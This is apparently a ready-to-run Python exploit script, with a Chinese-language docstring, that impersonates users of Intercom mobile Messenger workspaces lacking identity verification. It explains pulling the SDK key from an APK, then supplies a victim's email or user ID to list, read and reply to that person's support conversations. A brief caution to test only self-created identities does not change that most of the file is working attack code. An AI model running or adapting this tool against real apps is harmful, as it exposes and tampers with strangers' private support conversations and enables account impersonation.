#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
Intercom mobile Messenger identity impersonation (email / user_id only)
-----------------------------------------------------------------------
类: broken-authentication + IDOR（身份即凭据）
已实测: 2026-11-10，移动端工作区 config.identity_verification_enabled=false 时可用。

前置条件
--------
1. APP_ID   目标 Intercom workspace/app id。
2. SDK_KEY  "android_sdk-<hex>"，App 内嵌的**公开**移动 SDK key：
            unzip app.apk && grep -rao 'android_sdk-[0-9a-f]*' classes*.dex
            (反编译 smali 里搜 android_sdk- / Intercom.client().initialize)
3. 主机名   https://<APP_ID>-android.mobile-messenger.eu.intercom.io   (EU)
            https://<APP_ID>-android.mobile-messenger.intercom.io      (US)
4. 校验关闭  GET 或任一响应里的 config 块含 "identity_verification_enabled": false
            （web 工作区常见仍强制 user_hash → 403 missing_user_hash，只有移动端缺）

认证方式
--------
Authorization: Basic base64(APP_ID + ":" + SDK_KEY)   —— 全 App 通用，与用户无关
请求体再自报一个 user 对象：
    {"app_id": "<APP_ID>", "user": {"email": "victim@example.com", "type": "user"}}
或  {"app_id": "<APP_ID>", "user": {"user_id": "<业务侧 UUID>", "type": "user"}}
服务端拿它解析 contact，**不校验调用者身份** → 可读可写该用户全部支持会话。

判据
----
· 200 + conversation_parts / conversation_page.conversations 里有目标正文  → 读到
· reply 200 且消息出现在会话里                                             → 写到（完整冒名）
· 404 且与随机 conv id 的 404 逐字节同形 → email/user_id 与该会话不匹配（身份确实在起作用），换身份重试
· 403 且 body 含 missing_user_hash → 该工作区开了校验，此链路不通

用法
----
  export APP_ID=qk5kuu8r SDK_KEY=android_sdk-<REDACTED>
  python intercom_mobile_impersonation.py inbox  --email victim@example.com
  python intercom_mobile_impersonation.py read   --email victim@example.com --conv 215561228566702
  python intercom_mobile_impersonation.py reply  --email victim@example.com --conv 215561228566702 --text 'x'
  python intercom_mobile_impersonation.py read   --user-id <uuid> --conv <id>
  python intercom_mobile_impersonation.py create --email me@x.org --user-id <uuid> --text 'diagnostic'

注意
----
* 只用自建身份做验证，不要碰真实用户会话（读=泄露，写=篡改）。
* 附件 URL 在 conversation_parts 的 attachments 里，明文直链，可能带签名有效期。
* 同一份 contact 的 user_id 与 email 是两把钥匙；业务后端（如 cash-api）的 user_id UUID 可直接复用。
"""
import argparse, base64, json, os, sys, uuid

try:
    import requests
except ImportError:
    sys.exit("pip install requests")

PATHS = {
    "inbox":  "/messenger/mobile/conversations/inbox",
    "create": "/messenger/mobile/conversations",
}


def build(host, app, key):
    return "https://%s" % host if host.startswith("http") else "https://" + host


def hdrs(app, key):
    token = base64.b64encode(("%s:%s" % (app, key)).encode()).decode()
    return {
        "Authorization": "Basic " + token,
        "Content-Type": "application/json",
        "Accept": "application/json",
    }


def user_obj(args):
    if args.user_id:
        return {"user_id": args.user_id, "type": "user"}
    if args.email:
        u = {"email": args.email, "type": "user"}
        return u
    sys.exit("need --email or --user-id")


def call(args, path, body):
    r = requests.post(args.base + path, headers=hdrs(args.app, args.key),
                      data=json.dumps(body), timeout=args.timeout)
    print("[%s] %dB  POST %s" % (r.status_code, len(r.content), path))
    if r.status_code == 403 and "missing_user_hash" in r.text:
        print("  !! 工作区要求 user_hash（identity verification 开启）——此路由不通")
    if r.status_code == 404:
        print("  404：该 email/user_id 与该 conversation 不匹配，或 conversation 不存在"
              "（与随机 id 的 404 同形即说明身份过滤生效）")
    return r


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("mode", choices=["inbox", "read", "reply", "create", "config"])
    ap.add_argument("--app", default=os.environ.get("APP_ID"))
    ap.add_argument("--key", default=os.environ.get("SDK_KEY"))
    ap.add_argument("--host", default=None,
                    help="默认 <app>-android.mobile-messenger.eu.intercom.io")
    ap.add_argument("--email")
    ap.add_argument("--user-id", dest="user_id")
    ap.add_argument("--conv", help="conversation id")
    ap.add_argument("--text", default=None)
    ap.add_argument("--timeout", type=int, default=30)
    ap.add_argument("--raw", action="store_true", help="打印完整响应体（会话原文会很大）")
    args = ap.parse_args()

    if not args.app or not args.key:
        sys.exit("need --app/APP_ID and --key/SDK_KEY")
    args.base = build(args.host or ("%s-android.mobile-messenger.eu.intercom.io" % args.app),
                      args.app, args.key)

    if args.mode == "config":
        r = requests.get(args.base + "/messenger/mobile/config",
                         headers=hdrs(args.app, args.key), timeout=args.timeout)
        print(r.status_code, r.text[:800])
        return

    if args.mode == "create":
        if not args.text:
            sys.exit("create needs --text")
        body = {
            "app_id": args.app,
            "user": user_obj(args),
            "blocks": [{"type": "paragraph", "text": args.text}],
            "client_assigned_uuid": str(uuid.uuid4()),
        }
        r = call(args, PATHS["create"], body)
        print(json.dumps(r.json(), ensure_ascii=False)[:400])
        return

    if args.mode == "inbox":
        body = {"app_id": args.app, "user": user_obj(args)}
        r = call(args, PATHS["inbox"], body)
        print(r.text if args.raw else r.text[:1200])
        return

    if not args.conv:
        sys.exit("need --conv")
    if args.mode == "read":
        body = {"app_id": args.app, "user": user_obj(args)}
        r = call(args, "/messenger/mobile/conversations/%s" % args.conv, body)
        print(r.text if args.raw else r.text[:1500])
        return

    if args.mode == "reply":
        if not args.text:
            sys.exit("reply needs --text")
        body = {
            "app_id": args.app,
            "user": user_obj(args),
            "message_type": "comment",
            "blocks": [{"type": "paragraph", "text": args.text}],
            "client_assigned_uuid": str(uuid.uuid4()),
        }
        r = call(args, "/messenger/mobile/conversations/%s/reply" % args.conv, body)
        print(r.text[:600])


if __name__ == "__main__":
    main()
